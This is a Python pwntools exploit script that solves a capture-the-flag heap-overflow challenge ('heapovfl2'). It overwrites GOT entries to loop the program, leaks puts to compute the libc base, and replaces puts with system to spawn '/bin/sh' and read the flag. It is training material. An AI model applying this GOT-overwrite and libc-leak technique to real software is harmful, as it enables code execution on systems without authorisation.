from pwn import *
import re

libc = ELF('/lib/i386-linux-gnu/libc.so.6')
elf = ELF('./heapovfl2')
io = process('./heapovfl2')

# addresses needed to leak libc
printf_got = elf.got['printf']
puts_got = elf.got['puts']
input_func = elf.symbols['input_func']

# overflow to make pointer point at printf's GOT
payload = b"A" * 8
payload += p32(0) + p32(0x11)
payload += p32(0) + p32(printf_got)
io.sendlineafter(b"Task1 Desc: ", payload)

# overwrite printf's GOT with input_func to loop the program
io.sendlineafter(b"Task2 Desc: ", p32(input_func))

# leak in order to calculate libc_base
leak = io.recvuntil(b"Task1 Desc: ")
leak_actual = u32(leak[21:25])
libc_base = leak_actual - libc.symbols['puts']

# address of system calculated using libc_base
system = libc_base + libc.symbols['system']

# puts /bin/sh in the heap and sets up for final overwrite
payload2 = b"/bin/sh\x00"
payload2 += p32(0) + p32(0x11)
payload2 += p32(0) + p32(puts_got)
io.sendline(payload2)

# overwrites put's GOT with address of system
io.sendafter(b"Task2 Desc: ", p32(system))

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
